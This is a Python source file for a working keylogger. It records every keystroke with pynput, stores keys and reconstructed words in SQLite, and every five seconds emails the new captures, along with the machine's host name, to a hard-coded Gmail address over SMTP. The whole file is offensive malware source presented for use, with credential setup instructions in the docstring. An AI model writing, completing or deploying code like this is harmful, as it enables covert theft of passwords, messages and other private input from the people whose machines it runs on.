#!/usr/bin/env python3
"""Simple keylogger with periodic email exfiltration.

Keystrokes are stored in the local SQLite database exactly like the original
script:

- ``words``: one row per completed word (id, word, timestamp).
- ``keys``: one row per key event (id, key, timestamp), where ``key`` is
  the typed character (e.g. ``'h'``) or the special-key name
  (e.g. ``'backspace'``, ``'caps_lock'``, ``'space'``).

In addition, a background thread wakes up every ``SEND_INTERVAL`` seconds
(5 s), reads the rows recorded in the database since the previous send, and
emails them to ``MAIL_TO``.

Email credentials
-----------------
Gmail refuses normal account passwords for SMTP; an App Password is needed
(Google account > Security > 2-Step Verification > App passwords). Set the
credentials in the environment before running, e.g.:

    set KEYLOG_SMTP_USER=patrickmisamu77@gmail.com
    set KEYLOG_SMTP_PASS=xxxxxxxxxxxxxxxx
    python keylogger_email.py

Press Esc to stop the capture; a final send flushes whatever is still
pending. ``replay(db_path)`` re-injects the recorded keys via pynput.
"""

import os
import smtplib
import sqlite3
import sys
import threading
import time
from datetime import datetime
from email.message import EmailMessage

from pynput import keyboard
from pynput.keyboard import Controller, Key, KeyCode

DEFAULT_DB = "keylog.db"

# --- Exfiltration configuration -----------------------------------------
MAIL_TO = "patrickmisamu77@gmail.com"
SMTP_HOST = "smtp.gmail.com"
SMTP_PORT = 587
SMTP_USER = os.environ.get("KEYLOG_SMTP_USER", MAIL_TO)
SMTP_PASS = os.environ.get("KEYLOG_SMTP_PASS", "")  # Gmail App Password
SEND_INTERVAL = 5  # seconds between two exfiltrations


def init_db(path):
    conn = sqlite3.connect(path, check_same_thread=False)
    conn.execute(
        "CREATE TABLE IF NOT EXISTS words ("
        " id INTEGER PRIMARY KEY AUTOINCREMENT, "
        " word TEXT NOT NULL, "
        " timestamp REAL NOT NULL)"
    )
    conn.execute(
        "CREATE TABLE IF NOT EXISTS keys ("
        " id INTEGER PRIMARY KEY AUTOINCREMENT, "
        " key TEXT NOT NULL, "
        " timestamp REAL NOT NULL)"
    )
    conn.commit()
    return conn


def serialize_key(key):
    """Convert a pynput key to a storable string."""
    if key is None:
        return "unknown"
    if isinstance(key, keyboard.Key):
        return key.name
    char = getattr(key, "char", None)
    if char is not None:
        return char
    return "unknown"


def deserialize_key(s):
    """Map a stored key string back to a pynput key or KeyCode."""
    if len(s) == 1:
        return KeyCode.from_char(s)
    return Key[s]


class WordProcessor:
    """Turns key presses into completed words.

    A word is flushed when a space, Enter or Tab is pressed, or when a
    non-printable character arrives.
    """

    def __init__(self, on_word=None):
        self._current = []
        self._on_word = on_word

    def press(self, key):
        """Handle one key press.

        Returns True to keep the listener running, False to stop it.
        """
        if key == keyboard.Key.esc:
            return False
        if key == keyboard.Key.backspace:
            if self._current:
                self._current.pop()
            return True
        if key in (keyboard.Key.space, keyboard.Key.enter, keyboard.Key.tab):
            self.flush()
            return True
        char = getattr(key, "char", None)
        if char is not None:
            if char.isspace() or not char.isprintable():
                self.flush()
            else:
                self._current.append(char)
        return True

    def flush(self):
        word = "".join(self._current).strip()
        if word and self._on_word is not None:
            self._on_word(word)
        self._current = []


def capture(db_path):
    """Listen for keystrokes and store each completed word in the db."""
    conn = init_db(db_path)
    cur = conn.cursor()

    def record_key(key):
        cur.execute(
            "INSERT INTO keys (key, timestamp) VALUES (?, ?)",
            (serialize_key(key), time.time()),
        )
        conn.commit()

    def on_word(word):
        cur.execute(
            "INSERT INTO words (word, timestamp) VALUES (?, ?)",
            (word, time.time()),
        )
        conn.commit()

    proc = WordProcessor(on_word=on_word)

    def on_press(key):
        record_key(key)
        return proc.press(key)

    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()

    return conn


def replay(db_path):
    """Replay the recorded key events from the db.

    Reads the ``keys`` table in id order and re-injects each key via
    pynput's Controller (characters, backspace, caps lock, space, etc.).
    """
    conn = sqlite3.connect(db_path)
    cur = conn.execute("SELECT key FROM keys ORDER BY id")
    keys = [row[0] for row in cur.fetchall()]
    controller = Controller()
    for k in keys:
        key = deserialize_key(k)
        controller.press(key)
        controller.release(key)


# --- Email exfiltration ---------------------------------------------------


def fetch_new(db_path, state):
    """Read the rows inserted since the last successful send."""
    conn = sqlite3.connect(db_path, timeout=10)
    try:
        keys = conn.execute(
            "SELECT id, key, timestamp FROM keys WHERE id > ? ORDER BY id",
            (state["last_key_id"],),
        ).fetchall()
        words = conn.execute(
            "SELECT id, word, timestamp FROM words WHERE id > ? ORDER BY id",
            (state["last_word_id"],),
        ).fetchall()
        totals = conn.execute(
            "SELECT (SELECT COUNT(*) FROM keys), (SELECT COUNT(*) FROM words)"
        ).fetchone()
    finally:
        conn.close()
    return keys, words, totals


def build_message(keys, words, totals):
    """Build the report email from the extracted database rows."""
    now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    host = (
        os.environ.get("COMPUTERNAME")
        or os.environ.get("HOSTNAME")
        or "unknown"
    )

    msg = EmailMessage()
    msg["From"] = SMTP_USER
    msg["To"] = MAIL_TO
    msg["Subject"] = (
        f"[keylog] {host} - {len(keys)} keys / {len(words)} words - {now}"
    )

    lines = [
        "Keylogger report",
        f"Host     : {host}",
        f"Captured : {now}",
        f"Session  : {totals[0]} key events / {totals[1]} words total in db",
        "",
        f"New words ({len(words)})",
        "-" * 50,
    ]
    lines += [f"{i:>4}. {w}" for i, (_, w, _) in enumerate(words, 1)]

    lines += [
        "",
        "Reconstructed text (new words)",
        "-" * 50,
        " ".join(w for _, w, _ in words),
        "",
        f"New key events ({len(keys)})",
        "-" * 50,
    ]
    for kid, key, ts in keys:
        stamp = datetime.fromtimestamp(ts).strftime("%H:%M:%S")
        lines.append(f"{kid:>6}  {stamp}  {key}")

    msg.set_content("\n".join(lines) + "\n")
    return msg


def send_message(msg):
    with smtplib.SMTP(SMTP_HOST, SMTP_PORT, timeout=30) as smtp:
        smtp.ehlo()
        smtp.starttls()
        smtp.ehlo()
        smtp.login(SMTP_USER, SMTP_PASS)
        smtp.send_message(msg)


def exfiltrate(db_path, state):
    """Email the rows added since the last send.

    Returns True when a mail was actually sent. The id cursor only advances
    after a successful delivery, so a failed send is retried on the next run.
    """
    if not SMTP_USER or not SMTP_PASS:
        print(
            "[exfil] KEYLOG_SMTP_PASS not set; skipping send",
            file=sys.stderr,
        )
        return False
    try:
        keys, words, totals = fetch_new(db_path, state)
    except sqlite3.Error as exc:
        print(f"[exfil] database error: {exc}", file=sys.stderr)
        return False
    if not keys and not words:
        return False
    try:
        send_message(build_message(keys, words, totals))
    except Exception as exc:  # network/SMTP errors must not kill the listener
        print(f"[exfil] send failed: {exc}", file=sys.stderr)
        return False
    if keys:
        state["last_key_id"] = keys[-1][0]
    if words:
        state["last_word_id"] = words[-1][0]
    print(f"[exfil] sent {len(keys)} keys / {len(words)} words to {MAIL_TO}")
    return True


def exfil_loop(db_path, state):
    """Every SEND_INTERVAL seconds, ship whatever new rows exist."""
    while True:
        time.sleep(SEND_INTERVAL)
        exfiltrate(db_path, state)


def main():
    db_path = sys.argv[1] if len(sys.argv) > 1 else DEFAULT_DB

    # Make sure the tables exist before the sender thread starts.
    init_db(db_path).close()

    state = {"last_key_id": 0, "last_word_id": 0}
    if SMTP_USER and SMTP_PASS:
        threading.Thread(
            target=exfil_loop, args=(db_path, state), daemon=True
        ).start()
    else:
        print(
            "warning: set KEYLOG_SMTP_USER / KEYLOG_SMTP_PASS "
            "(Gmail App Password) to enable email exfiltration",
            file=sys.stderr,
        )

    capture(db_path)  # blocks until Esc is pressed

    # Flush anything recorded after the last periodic send.
    if SMTP_USER and SMTP_PASS:
        exfiltrate(db_path, state)

    # After capture, also show the replayed text (words joined by spaces).
    conn = sqlite3.connect(db_path)
    cur = conn.execute("SELECT word FROM words ORDER BY id")
    print(" ".join(row[0] for row in cur.fetchall()))


if __name__ == "__main__":
    main()
